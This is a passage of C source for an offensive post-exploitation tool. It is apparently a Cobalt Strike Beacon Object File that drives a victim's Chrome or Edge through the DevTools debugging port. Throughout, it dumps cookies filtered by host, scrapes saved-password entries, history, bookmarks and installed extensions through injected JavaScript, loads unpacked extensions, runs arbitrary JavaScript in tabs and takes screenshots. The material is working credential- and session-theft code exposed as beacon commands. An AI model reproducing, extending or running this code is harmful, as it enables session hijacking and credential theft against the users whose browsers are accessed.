  if (!filter_len || domain_len < filter_len) return 0;
  const char* suffix = domain + domain_len - filter_len;
  if (!s_n_ieq(suffix, filter, filter_len)) return 0;
  return domain_len == filter_len || suffix[-1] == '.';
}

static int filter_cookie_response(const BUF* response, const char* filter, BUF* output,
                                  unsigned int* matched) {
  const char* end = response->data + response->len;
  const char* key = s_find_range(response->data, end, "\"cookies\"");
  if (!key) return 0;
  const char* p = key + 9;
  while (p < end && *p != '[') p++;
  if (p == end) return 0;

  int ok = buf_append(output, "{\"result\":{\"cookies\":[", CDPTK_MAX_HTTP);
  int depth = 0, in_string = 0, escape = 0, first = 1;
  const char* object = 0;
  *matched = 0;
  for (p++; ok && p < end; p++) {
    char c = *p;
    if (in_string) {
      if (escape) escape = 0;
      else if (c == '\\') escape = 1;
      else if (c == '"') in_string = 0;
      continue;
    }
    if (c == '"') { in_string = 1; continue; }
    if (c == '{') {
      if (depth == 0) object = p;
      depth++;
    } else if (c == '}') {
      if (depth < 1) return 0;
      depth--;
      if (depth == 0 && object) {
        char domain[512] = {0};
        if (json_get_string_range(object, p + 1, "domain", domain, sizeof(domain)) &&
            cookie_domain_matches(domain, filter)) {
          if (!first) ok = buf_append(output, ",", CDPTK_MAX_HTTP);
          if (ok) ok = buf_append_n(output, object, (DWORD)(p + 1 - object), CDPTK_MAX_HTTP);
          if (ok) { first = 0; (*matched)++; }
        }
        object = 0;
      }
    } else if (c == ']' && depth == 0) {
      break;
    }
  }
  if (!ok || depth != 0 || p >= end) return 0;
  ok = buf_append(output, "],\"hostFilter\":", CDPTK_MAX_HTTP) &&
       buf_append_json_string(output, filter, CDPTK_MAX_HTTP) &&
       buf_append(output, ",\"matched\":", CDPTK_MAX_HTTP) &&
       buf_append_uint(output, *matched, CDPTK_MAX_HTTP) &&
       buf_append(output, "}}", CDPTK_MAX_HTTP);
  return ok;
}

static int operation_cookies(INTERNET_PORT port, const char* arg1, const char* arg2) {
  const char* filter = s_eq(arg1, "--host") ? arg2 : arg1;
  if (!filter || !*filter)
    return operation_simple_browser(port, "Storage.getCookies", "{}");
  if (!valid_host_filter(filter)) {
    out_error("cookie host filter must be a hostname or leading wildcard such as *.service-now.com");
    return 0;
  }

  BUF response = {0}, filtered = {0};
  unsigned int matched = 0;
  int ok = with_browser_command(port, "Storage.getCookies", "{}", 0, &response) &&
           !cdp_error(&response);
  if (!ok) {
    out_error("cookie collection failed");
  } else if (!filter_cookie_response(&response, filter, &filtered, &matched)) {
    out_error("cookie response parsing failed");
    ok = 0;
  } else {
    ok = out_artifact("cdptk-cookies.json", (BYTE*)filtered.data, filtered.len);
  }
  buf_free(&filtered);
  buf_free(&response);
  return ok;
}

static int operation_snapshot(INTERNET_PORT port, const char* selector, const char* kind) {
  TARGET target; bytes_zero(&target, sizeof(target));
  if (!resolve_target(port, selector, &target) || !target.ws[0]) {
    out_error("snapshot target not found"); return 0;
  }
  CDP c; BUF response = {0};
  if (!cdp_open(&c, port, target.ws)) { out_error("target WebSocket connection failed"); return 0; }
  int ok;
  if (kind && s_eq(kind, "dom"))
    ok = cdp_send(&c, "DOMSnapshot.captureSnapshot", "{\"computedStyles\":[]}", 0, &response);
  else
    ok = cdp_send(&c, "Accessibility.getFullAXTree", "{}", 0, &response);
  if (!ok || cdp_error(&response)) {
    if (response.data) out_text(response.data); else out_error("snapshot command failed");
    ok = 0;
  } else ok = out_artifact("cdptk-snapshot.json", (BYTE*)response.data, response.len);
  buf_free(&response); cdp_close(&c); return ok;
}

static int operation_extensions_load(INTERNET_PORT port, const char* path, int incognito) {
  CDP c; BUF version = {0}, attach = {0}, response = {0}, params = {0};
  bytes_zero(&c, sizeof(c));
  char session_id[128] = {0};
  int ok = cdp_open_browser(&c, port, &version) &&
           cdp_send(&c, "Target.attachToBrowserTarget", "{}", 0, &attach) &&
           !cdp_error(&attach) && json_get_string(attach.data, "sessionId", session_id, sizeof(session_id));
  if (!ok) { out_error("browser target attach failed"); goto done; }
  ok = buf_append(&params, "{\"path\":", CDPTK_MAX_HTTP) &&
       buf_append_json_string(&params, path, CDPTK_MAX_HTTP) &&
       buf_append(&params, incognito ? ",\"enableInIncognito\":true}" :
                                      ",\"enableInIncognito\":false}", CDPTK_MAX_HTTP) &&
       cdp_send(&c, "Extensions.loadUnpacked", params.data, session_id, &response) &&
       !cdp_error(&response);
  if (response.data) out_text(response.data); else if (!ok) out_error("extension load failed");
done:
  buf_free(&params); buf_free(&response); buf_free(&attach); buf_free(&version); cdp_close(&c);
  return ok;
}

static const char* JS_DEEP_SCRAPE =
"(()=>{const seen=new Set(),roots=[document],lines=[],items=[],ls=new Set();"
"const clean=v=>String(v||'').replace(/\\u00a0/g,' ').replace(/[ \\t\\r\\f\\v]+/g,' ').trim();"
"const push=v=>{for(const r of String(v||'').split(/\\n+/)){const x=clean(r);if(x&&!ls.has(x)&&lines.length<300){ls.add(x);lines.push(x)}}};"
"function visit(n){if(!n||seen.has(n))return;seen.add(n);if(n.nodeType===Node.ELEMENT_NODE){const e=n;"
"const a=clean(e.getAttribute&&e.getAttribute('aria-label')),ti=clean(e.getAttribute&&e.getAttribute('title')),"
"ro=clean(e.getAttribute&&e.getAttribute('role')),id=clean(e.id||''),tag=clean(e.tagName||'').toLowerCase(),"
"h=clean(e.href||(e.getAttribute&&e.getAttribute('href')));if((a||ti||h)&&items.length<200)items.push({tag,aria:a,title:ti,role:ro,id,href:h});"
"if(e.shadowRoot){roots.push(e.shadowRoot);visit(e.shadowRoot)}}for(const c of(n.children?Array.from(n.children):[]))visit(c)}"
"visit(document);for(const r of roots)push(r.body?.innerText||r.host?.innerText||'');"
"return{url:location.href,title:document.title,readyState:document.readyState,lines,items}})()";

static const char* JS_BOOKMARKS =
"(()=>typeof chrome!=='undefined'&&chrome.bookmarks&&chrome.bookmarks.getTree?chrome.bookmarks.getTree():undefined)()";
static const char* JS_PASSWORDS =
"(()=>{const s=document.querySelector('password-manager-app')?.shadowRoot?.querySelector('passwords-section');"
"const g=s?.__data?.groups_;if(!g)return undefined;return g.map(x=>({site:x.name||'',icon_url:x.iconUrl||'',"
"entry_count:(x.entries||[]).length,entries:(x.entries||[]).map(e=>({username:e.username||'',id:e.id,hidden:!!e.hidden,"
"stored_in:e.storedIn||'',is_passkey:!!e.isPasskey,affiliated_domains:(e.affiliatedDomains||[]).map(d=>({name:d.name||'',signon_realm:d.signonRealm||'',url:d.url||''}))}))}))})()";
static const char* JS_EXTENSIONS =
"(()=>{const m=document.querySelector('extensions-manager'),a=m?.extensions_;if(!a)return undefined;return a.map(e=>({"
"id:e.id||'',name:e.name||'',version:e.version||'',description:e.description||'',state:e.state||'',type:e.type||'',"
"location:e.location||'',options_url:e.optionsPage?.url||'',permissions:(e.permissions?.simplePermissions||[]).map(p=>p.message||''),"
"views:(e.views||[]).map(v=>({type:v.type||'',url:v.url||'',incognito:!!v.incognito}))}))})()";

static int build_history_js(BUF* js, const char* query) {
  return buf_append(js, "(()=>{const q=", CDPTK_MAX_HTTP) &&
         buf_append_json_string(js, query ? query : "", CDPTK_MAX_HTTP) &&
         buf_append(js, ".toLowerCase();const l=document.querySelector('history-app')?.shadowRoot?.querySelector('history-list');"
                        "const a=l?.historyData_;if(!a)return undefined;return a.filter(x=>!q||String(x.title||x.pageTitle||'').toLowerCase().includes(q)||String(x.url||'').toLowerCase().includes(q)).slice(0,100)})()",
                    CDPTK_MAX_HTTP);
}

static int build_history_deep_js(BUF* js, const char* query) {
  return buf_append(js, "(()=>{const q=", CDPTK_MAX_HTTP) &&
         buf_append_json_string(js, query ? query : "", CDPTK_MAX_HTTP) &&
         buf_append(js,
          ".toLowerCase(),seen=new Set(),roots=[],out=[],urls=new Set();"
          "function walk(n){if(!n||seen.has(n))return;seen.add(n);if(n.nodeType===Node.ELEMENT_NODE&&n.shadowRoot){roots.push(n.shadowRoot);walk(n.shadowRoot)}"
          "for(const c of(n.children?Array.from(n.children):[]))walk(c)}walk(document);roots.unshift(document);"
          "for(const r of roots){const lines=String(r.body?.innerText||r.host?.innerText||'').split(/\\n+/).map(x=>x.trim()).filter(Boolean);"
          "for(let i=0;i<lines.length&&out.length<100;i++){const u=lines[i];if(!/^(https?|file):\\/\\//i.test(u)||urls.has(u))continue;"
          "let t=i?lines[i-1]:'';if(!q&&t===u)t='';if(q&&!(t+' '+u).toLowerCase().includes(q))continue;urls.add(u);out.push({title:t,url:u})}}return out})()",
          CDPTK_MAX_HTTP);
}

static int evaluate(CDP* page, const char* expression, BUF* response) {
  BUF params = {0};
  int ok = buf_append(&params, "{\"expression\":", CDPTK_MAX_HTTP) &&
           buf_append_json_string(&params, expression, CDPTK_MAX_HTTP) &&
           buf_append(&params, ",\"returnByValue\":true,\"awaitPromise\":true,\"userGesture\":true}",
                      CDPTK_MAX_HTTP) &&
           cdp_send(page, "Runtime.evaluate", params.data, 0, response);
  buf_free(&params); return ok;
}

static int operation_eval(INTERNET_PORT port, const char* selector, const char* expression) {
  TARGET target;
  bytes_zero(&target, sizeof(target));
  if (!selector || !*selector) {
    out_error("eval requires an exact target ID");
    return 0;
  }
  if (!expression || !*expression) {
    out_error("eval requires a JavaScript expression");
    return 0;
  }
  if (!resolve_target(port, selector, &target) || !target.ws[0]) {
    out_error("eval target not found");
    return 0;
  }
  if (!s_eq(target.id, selector)) {
    out_error("eval requires the complete target ID, not an index or partial selector");
    return 0;
  }

  CDP page;
  BUF response = {0};
  bytes_zero(&page, sizeof(page));
  if (!cdp_open(&page, port, target.ws)) {
    out_error("eval target WebSocket connection failed");
    return 0;
  }

  int ok = evaluate(&page, expression, &response);
  if (!ok || !response.data) {
    out_error("Runtime.evaluate failed");
    ok = 0;
  } else {
    int protocol_error = cdp_error(&response);
    int js_exception = s_contains_range(response.data, response.data + response.len,
                                        "\"exceptionDetails\"");
    int downloaded = out_artifact("cdptk-eval.json", (BYTE*)response.data, response.len);
    if (!downloaded) ok = 0;
    else if (js_exception) { out_error("JavaScript exception; details downloaded"); ok = 0; }
    else if (protocol_error) { out_error("Runtime.evaluate returned a protocol error"); ok = 0; }
  }
  buf_free(&response);
  cdp_close(&page);
  return ok;
}

static int operation_webui(INTERNET_PORT port, const char* kind, const char* query) {
  CDP browser, page; BUF version = {0}, create = {0}, params = {0}, response = {0};
  bytes_zero(&browser, sizeof(browser));
  bytes_zero(&page, sizeof(page));
  char product[256] = {0}, target_id[128] = {0};
  int edge = 0, ok = cdp_open_browser(&browser, port, &version);
  if (!ok) { out_error("browser WebSocket connection failed"); goto done; }
  json_get_string(version.data, "Browser", product, sizeof(product));
  edge = s_contains_range(product, product + s_len(product), "Edg/");
  const char* url = s_eq(kind, "bookmarks") ? (edge ? "edge://favorites/" : "chrome://bookmarks/") :
                    s_eq(kind, "history") ? (edge ? "edge://history/all" : "chrome://history/") :
                    s_eq(kind, "saved-passwords") ? (edge ? "edge://settings/autofill/passwords" : "chrome://password-manager/passwords") :
                    (edge ? "edge://extensions/" : "chrome://extensions/");
  ok = buf_append(&params, "{\"url\":", CDPTK_MAX_HTTP) &&
       buf_append_json_string(&params, url, CDPTK_MAX_HTTP) &&
       buf_append(&params, s_eq(kind, "saved-passwords") ? "}" : ",\"background\":true}", CDPTK_MAX_HTTP) &&
       cdp_send(&browser, "Target.createTarget", params.data, 0, &create) && !cdp_error(&create) &&
       json_get_string(create.data, "targetId", target_id, sizeof(target_id));
  if (!ok) { out_error("temporary WebUI target creation failed"); goto done; }
  TARGET target; bytes_zero(&target, sizeof(target));
  for (int i = 0; i < 30 && !target.ws[0]; i++) {
    BUF list = {0};
    if (get_target_list(port, &list)) select_target(list.data, target_id, &target);
    buf_free(&list);
    if (!target.ws[0]) KERNEL32$Sleep(200);
  }
  if (!target.ws[0] || !cdp_open(&page, port, target.ws)) { out_error("WebUI target attach failed"); ok = 0; goto cleanup_target; }
  BUF enabled = {0};
  cdp_send(&page, "Runtime.enable", "{}", 0, &enabled); buf_free(&enabled);
  cdp_send(&page, "Page.enable", "{}", 0, &enabled); buf_free(&enabled);
  KERNEL32$Sleep(s_eq(kind, "saved-passwords") ? 2500 : 1500);
  BUF dynamic_js = {0};
  const char* expression = s_eq(kind, "bookmarks") ? JS_BOOKMARKS :
                           s_eq(kind, "saved-passwords") ? JS_PASSWORDS :
                           s_eq(kind, "extensions") ? JS_EXTENSIONS : 0;
  if (s_eq(kind, "history")) { build_history_js(&dynamic_js, query); expression = dynamic_js.data; }
  ok = expression && evaluate(&page, expression, &response) && !cdp_error(&response);
  BUF fallback_js = {0};
  if (!ok || s_contains_range(response.data ? response.data : "", response.data ? response.data + response.len : "", "\"type\":\"undefined\"") ||
      s_contains_range(response.data ? response.data : "", response.data ? response.data + response.len : "", "exceptionDetails")) {
    buf_free(&response);
    const char* fallback = JS_DEEP_SCRAPE;
    if (s_eq(kind, "history") && build_history_deep_js(&fallback_js, query)) fallback = fallback_js.data;
    ok = evaluate(&page, fallback, &response) && !cdp_error(&response);
  }
  if (ok) {
    char name[64] = "cdptk-webui.json";
    if (s_eq(kind, "bookmarks")) bytes_copy(name, "cdptk-bookmarks.json", 21);
    else if (s_eq(kind, "history")) bytes_copy(name, "cdptk-history.json", 19);
    else if (s_eq(kind, "saved-passwords")) bytes_copy(name, "cdptk-saved-passwords.json", 27);
    else if (s_eq(kind, "extensions")) bytes_copy(name, "cdptk-extensions.json", 22);
    ok = out_artifact(name, (BYTE*)response.data, response.len);
  } else if (response.data) out_text(response.data); else out_error("WebUI collection failed");
  buf_free(&fallback_js); buf_free(&dynamic_js); buf_free(&response); cdp_close(&page);
cleanup_target:
  buf_free(&params); make_one_string_params(&params, "targetId", target_id);
  BUF close = {0}; cdp_send(&browser, "Target.closeTarget", params.data, 0, &close); buf_free(&close);
done:
  buf_free(&params); buf_free(&create); buf_free(&version); cdp_close(&browser); return ok;
}

static int dispatch(const char* command, INTERNET_PORT port, const char* arg1, const char* arg2,
                    int flags) {
  if (port < 1) port = 9222;
  if (s_eq(command, "discover")) return operation_discover(port);
  if (s_eq(command, "tabs")) return operation_tabs(port);
  if (s_eq(command, "screenshot")) return operation_screenshot(port, arg1, flags & 1);
  if (s_eq(command, "cookies")) return operation_cookies(port, arg1, arg2);
  if (s_eq(command, "page-new")) return operation_page_new(port, arg1, arg2);
  if (s_eq(command, "page-close")) return operation_page_close(port, arg1);
  if (s_eq(command, "contexts")) return operation_simple_browser(port, "Target.getBrowserContexts", "{}");
  if (s_eq(command, "context-dispose")) return operation_context_dispose(port, arg1);
  if (s_eq(command, "snapshot")) return operation_snapshot(port, arg1, arg2);
  if (s_eq(command, "extensions-load")) return operation_extensions_load(port, arg1, flags & 1);
  if (s_eq(command, "eval")) return operation_eval(port, arg1, arg2);
  if (s_eq(command, "bookmarks") || s_eq(command, "history") ||
      s_eq(command, "saved-passwords") || s_eq(command, "extensions"))
    return operation_webui(port, command, arg1);
  out_error("unknown command");
  return 0;
}

#ifdef BOF
static void copy_arg(char* dst, DWORD cap, char* src, int len) {
  DWORD n = len > 0 ? (DWORD)len : 0;
  if (n >= cap) n = cap - 1;
  if (n) bytes_copy(dst, src, n);
  dst[n] = 0;
}

static int parse_port_arg(datap* parser) {
  int port = BeaconDataInt(parser);
  return port > 0 ? port : 9222;
}

static void parse_string_arg(datap* parser, char* dst, DWORD cap) {
  int len = 0;
  char* value = BeaconDataExtract(parser, &len);
  copy_arg(dst, cap, value, len);
}

static void run_eval_blob(INTERNET_PORT port, const char* target, char* expression,
                          int expression_len) {
  char* eval_expression = 0;
  char* eval_copy = 0;
  if (!expression || expression_len < 1) {
    out_error("eval requires a JavaScript expression");
    return;
  }
  DWORD payload_len = (DWORD)expression_len;
  if (expression[expression_len - 1] == 0) payload_len--;
  if (payload_len > CDPTK_MAX_EVAL) {
    out_error("eval expression exceeds 65535 bytes");
    return;
  }
  if (expression[expression_len - 1] == 0) {
    eval_expression = expression;
  } else {
    eval_copy = (char*)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), 0,
                                          (SIZE_T)payload_len + 1);
    if (!eval_copy) {
      out_error("unable to allocate the JavaScript expression");
      return;
    }
    bytes_copy(eval_copy, expression, payload_len);
    eval_copy[payload_len] = 0;
    eval_expression = eval_copy;
  }
  dispatch("eval", port, target, eval_expression, 0);
  if (eval_copy) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, eval_copy);
}

void go_discover(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; BeaconDataParse(&parser, args, alen);
  dispatch("discover", (INTERNET_PORT)parse_port_arg(&parser), "", "", 0);
  printoutput(TRUE);
}

void disc(char* args, int alen) { go_discover(args, alen); }

void go_tabs(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; BeaconDataParse(&parser, args, alen);
  dispatch("tabs", (INTERNET_PORT)parse_port_arg(&parser), "", "", 0);
  printoutput(TRUE);
}

void tabs(char* args, int alen) { go_tabs(args, alen); }

void go_cookies(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char host[512] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, host, sizeof(host));
  dispatch("cookies", (INTERNET_PORT)port, host, "", 0);
  printoutput(TRUE);
}

void cookie(char* args, int alen) { go_cookies(args, alen); }

void go_page_new(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char url[4096] = {0}, mode[32] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, url, sizeof(url));
  parse_string_arg(&parser, mode, sizeof(mode));
  dispatch("page-new", (INTERNET_PORT)port, url, mode, 0);
  printoutput(TRUE);
}

void pgnew(char* args, int alen) { go_page_new(args, alen); }

void go_page_close(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char target[128] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, target, sizeof(target));
  dispatch("page-close", (INTERNET_PORT)port, target, "", 0);
  printoutput(TRUE);
}

void pgclose(char* args, int alen) { go_page_close(args, alen); }

void go_contexts(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; BeaconDataParse(&parser, args, alen);
  dispatch("contexts", (INTERNET_PORT)parse_port_arg(&parser), "", "", 0);
  printoutput(TRUE);
}

void ctxs(char* args, int alen) { go_contexts(args, alen); }

void go_context_dispose(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char context[128] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, context, sizeof(context));
  dispatch("context-dispose", (INTERNET_PORT)port, context, "", 0);
  printoutput(TRUE);
}

void ctxdel(char* args, int alen) { go_context_dispose(args, alen); }

void go_screenshot(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char target[512] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, target, sizeof(target));
  int full_page = BeaconDataInt(&parser);
  dispatch("screenshot", (INTERNET_PORT)port, target, "", full_page ? 1 : 0);
  printoutput(TRUE);
}

void screen(char* args, int alen) { go_screenshot(args, alen); }

void go_snapshot(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char target[512] = {0}, kind[16] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, target, sizeof(target));
  parse_string_arg(&parser, kind, sizeof(kind));
  dispatch("snapshot", (INTERNET_PORT)port, target, kind, 0);
  printoutput(TRUE);
}

void snap(char* args, int alen) { go_snapshot(args, alen); }

void go_extensions_load(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char path[4096] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, path, sizeof(path));
  int incognito = BeaconDataInt(&parser);
  dispatch("extensions-load", (INTERNET_PORT)port, path, "", incognito ? 1 : 0);
  printoutput(TRUE);
}

void extload(char* args, int alen) { go_extensions_load(args, alen); }

void go_bookmarks(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; BeaconDataParse(&parser, args, alen);
  dispatch("bookmarks", (INTERNET_PORT)parse_port_arg(&parser), "", "", 0);
  printoutput(TRUE);
}

void bmarks(char* args, int alen) { go_bookmarks(args, alen); }

void go_history(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char query[1024] = {0}; BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, query, sizeof(query));
  dispatch("history", (INTERNET_PORT)port, query, "", 0);
  printoutput(TRUE);
}

void hist(char* args, int alen) { go_history(args, alen); }

void go_saved_passwords(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; BeaconDataParse(&parser, args, alen);
  dispatch("saved-passwords", (INTERNET_PORT)parse_port_arg(&parser), "", "", 0);
  printoutput(TRUE);
}

void savpwd(char* args, int alen) { go_saved_passwords(args, alen); }

void go_extensions(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; BeaconDataParse(&parser, args, alen);
  dispatch("extensions", (INTERNET_PORT)parse_port_arg(&parser), "", "", 0);
  printoutput(TRUE);
}

void exts(char* args, int alen) { go_extensions(args, alen); }

void go_eval_file(char* args, int alen) {
  if (!output_begin()) return;
  datap parser; char target[128] = {0}; int expression_len = 0;
  BeaconDataParse(&parser, args, alen);
  int port = parse_port_arg(&parser); parse_string_arg(&parser, target, sizeof(target));
  char* expression = BeaconDataExtract(&parser, &expression_len);
  run_eval_blob((INTERNET_PORT)port, target, expression, expression_len);
  printoutput(TRUE);
}

void eval(char* args, int alen) { go_eval_file(args, alen); }

static void go_generic(char* args, int alen) {
  if (!output_begin()) return;
  datap parser;
  int n = 0, arg2_len = 0;
  char command[64] = {0}, arg1[4096] = {0}, arg2[256] = {0};
  BeaconDataParse(&parser, args, alen);
  char* p = BeaconDataExtract(&parser, &n); copy_arg(command, sizeof(command), p, n);
  int port = BeaconDataInt(&parser);
  p = BeaconDataExtract(&parser, &n); copy_arg(arg1, sizeof(arg1), p, n);
  p = BeaconDataExtract(&parser, &arg2_len);
  if (s_eq(command, "eval")) {
    BeaconDataInt(&parser);
    if (!command[0]) {
      out_error("command required");
      printoutput(TRUE);
      return;
    }
    run_eval_blob((INTERNET_PORT)port, arg1, p, arg2_len);
    printoutput(TRUE);
    return;
  } else {
    copy_arg(arg2, sizeof(arg2), p, arg2_len);
  }
  int flags = BeaconDataInt(&parser);
  if (!command[0]) { out_error("command required"); printoutput(TRUE); return; }
  dispatch(command, (INTERNET_PORT)port, arg1, arg2, flags);
  printoutput(TRUE);
}

void go(char* args, int alen) { go_generic(args, alen); }
#else
int main(int argc, char** argv) {
  if (argc < 2) {
    fprintf(stderr, "usage: cdptk-c <command> [port] [arg1] [arg2] [flags]\n");
    return 2;
  }
  int port = argc > 2 ? atoi(argv[2]) : 9222;
  const char* arg1 = argc > 3 ? argv[3] : "";
  const char* arg2 = argc > 4 ? argv[4] : "";
  int flags = argc > 5 ? atoi(argv[5]) : 0;
  return dispatch(argv[1], (INTERNET_PORT)port, arg1, arg2, flags) ? 0 : 1;
}
#endif
